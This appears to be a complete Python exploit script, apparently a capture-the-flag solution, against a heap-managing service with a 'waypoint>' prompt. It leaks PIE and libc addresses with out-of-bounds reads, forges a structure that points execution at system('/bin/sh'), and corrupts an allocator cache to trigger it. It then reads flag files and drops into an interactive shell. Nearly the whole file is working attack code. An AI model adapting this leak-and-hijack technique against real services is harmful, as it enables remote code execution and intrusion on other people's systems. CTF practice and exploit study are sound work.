#!/usr/bin/env python3
import sys, os, struct, time, select

OFF_SYSTEM = 0x58750
OFF_WRITE = 0x11c7f0
OFF_BINSH = 0x1cc42f
OFF_CALLBACK = 0x28e0
WORKSPACE = 0xb000
TARGET = 0xc000
SZ = 0x20000
PROMPT = b"waypoint> "

def p64(x): return struct.pack("<Q", x & (2**64-1))
def u64(b): return struct.unpack("<Q", b.ljust(8, b"\0"))[0]

class Tube:
    def __init__(self, host=None, port=None):
        if host:
            import socket
            self.sock = socket.create_connection((host, port))
            self.p = None
        else:
            import subprocess
            run = os.environ.get("RUN", "./dist/run.sh")
            self.p = subprocess.Popen([run], stdin=subprocess.PIPE,
                                      stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                      bufsize=0)
            self.sock = None

    def _fd(self):
        return self.sock.fileno() if self.sock else self.p.stdout.fileno()

    def send(self, b):
        if isinstance(b, str): b = b.encode()
        if self.sock: self.sock.sendall(b)
        else:
            os.write(self.p.stdin.fileno(), b)

    def recvn(self, n, t=10.0):
        buf = b""; end = time.time() + t; fd = self._fd()
        while len(buf) < n and time.time() < end:
            r, _, _ = select.select([fd], [], [], 0.3)
            if r:
                c = self.sock.recv(n - len(buf)) if self.sock else os.read(fd, n - len(buf))
                if not c: break
                buf += c
        return buf

    def recv_until(self, tok, t=10.0):
        if isinstance(tok, str): tok = tok.encode()
        buf = b""; end = time.time() + t; fd = self._fd()
        while tok not in buf and time.time() < end:
            r, _, _ = select.select([fd], [], [], 0.3)
            if r:
                c = self.sock.recv(4096) if self.sock else os.read(fd, 4096)
                if not c: break
                buf += c
        return buf


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else None
    port = int(sys.argv[2]) if len(sys.argv) > 2 else None
    t = Tube(host, port)
    t.recv_until(PROMPT)

    nid = 0

    def register(size):
        nonlocal nid
        t.send("register %d\n" % size); t.recv_until(PROMPT)
        i = nid; nid += 1; return i

    def assign(name="A"):
        nonlocal nid
        t.send("assign %s\n" % name); t.recv_until(PROMPT)
        i = nid; nid += 1; return i

    def reserve(size):
        nonlocal nid
        t.send("reserve %d\n" % size); t.recv_until(PROMPT)
        i = nid; nid += 1; return i

    def audit(i, off, length):
        t.send("audit %d %d %d\n" % (i, off, length))
        data = t.recvn(length)
        t.recv_until(PROMPT)
        return data

    def calibrate(i, off, raw):
        t.send("calibrate %d %d %d\n" % (i, off, len(raw)))
        time.sleep(0.05); t.send(raw)
        return t.recv_until(PROMPT)

    def release(i):
        t.send("release %d\n" % i); return t.recv_until(PROMPT)

    def upload(raw):
        t.send("upload %d\n" % len(raw)); time.sleep(0.05); t.send(raw)
        return t.recv_until(PROMPT)

    def align(size):
        t.send("align %d\n" % size); return t.recv_until(PROMPT)

    LEAKN = int(os.environ.get("LEAKN", "230"))
    CHANS = int(os.environ.get("CHANS", "40"))
    every = max(2, LEAKN // CHANS)
    contacts = []
    for i in range(LEAKN):
        if i % every == every // 2:
            assign("A")
        else:
            contacts.append(register(0x80))

    DEBUG = os.environ.get("DEBUG")
    pie = libc = None
    links = 0
    saw_node = False
    nonzero = 0
    for n, cid in enumerate(contacts):
        back = audit(cid, -0x200, 0x200)
        fwd = audit(cid, 0, 0x80)
        if b"NODE" in fwd:
            saw_node = True
        if any(back) or any(fwd):
            nonzero += 1
        if DEBUG and n < 3:
            sys.stderr.write("[dbg] contact/%d fwd[:16]=%s back_nz=%d\n"
                             % (cid, fwd[:16].hex(), sum(1 for x in back if x)))
        win = back + fwd
        start = 0
        while True:
            j = win.find(b"LINK!!", start)
            if j < 0: break
            start = j + 1
            if j + 0x20 > len(win): continue
            links += 1
            v30 = u64(win[j + 0x10:j + 0x18])
            v38 = u64(win[j + 0x18:j + 0x20])
            if v30 & 0xfff != (OFF_CALLBACK & 0xfff): continue
            pie = v30 - OFF_CALLBACK
            libc = v38 - OFF_WRITE
            break
        if pie is not None:
            break

    if pie is None:
        sys.stderr.write("[!] leak failed. diag: LINK seen=%d NODE seen=%s nonzero reads=%d/%d\n"
                         % (links, saw_node, nonzero, len(contacts)))
        if not saw_node:
            sys.stderr.write("    -> in-bounds reads returned no 'NODE' magic: the audit\n"
                             "       (process_vm_readv) read primitive is not returning data\n"
                             "       in this environment, or the stream is desynced.\n")
        else:
            sys.stderr.write("    -> reads work but no channel landed in range; raise CHANS.\n")
        sys.exit(1)
    sys.stderr.write("[*] pie  = %#x\n" % pie)
    sys.stderr.write("[*] libc = %#x\n" % libc)
    if pie & 0xfff or libc & 0xfff:
        sys.stderr.write("[!] misaligned leak, abort\n"); sys.exit(1)

    system = libc + OFF_SYSTEM
    binsh  = libc + OFF_BINSH
    tgt    = pie + TARGET

    U = tgt + 8
    pkt = bytearray(0xf0)
    pkt[0:8] = p64(U)
    def greg(off, val): pkt[8 + off:8 + off + 8] = p64(val)
    greg(0x68, binsh)
    greg(0xa0, tgt + 0xd00)
    greg(0xa8, system)
    greg(0xe0, tgt + 0x200)
    upload(bytes(pkt))

    commit_base = pie + WORKSPACE
    got = False
    cands = [SZ + 0x1000 + d for d in (0, 0x10, -0x10, 0x20, -0x20)]
    for cs in cands:
        rid = reserve(SZ)
        calibrate(rid, -0x30, p64(commit_base) + p64(cs))
        release(rid)
        resp = align(SZ)
        if b"aligned" in resp:
            sys.stderr.write("[*] aligned with commitSize=%#x -> wrote packet @ %#x\n" % (cs, tgt))
            got = True
            break
    if not got:
        sys.stderr.write("[!] secondary cache align failed\n"); sys.exit(1)

    t.send("wake\n")
    time.sleep(0.3)
    t.send("echo PWNED; id; cat flag* /flag* 2>/dev/null; echo DONE\n")
    time.sleep(0.6)
    out = t.recv_until(b"DONE", 3.0)
    sys.stdout.write(out.decode("latin1", "replace"))
    sys.stdout.write("\n[*] interactive (Ctrl-C to exit)\n")

    fd = t._fd()
    try:
        while True:
            r, _, _ = select.select([fd, sys.stdin], [], [], 0.5)
            if fd in r:
                c = t.sock.recv(4096) if t.sock else os.read(fd, 4096)
                if not c: break
                sys.stdout.write(c.decode("latin1", "replace")); sys.stdout.flush()
            if sys.stdin in r:
                line = sys.stdin.readline()
                if not line: break
                t.send(line)
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    main()
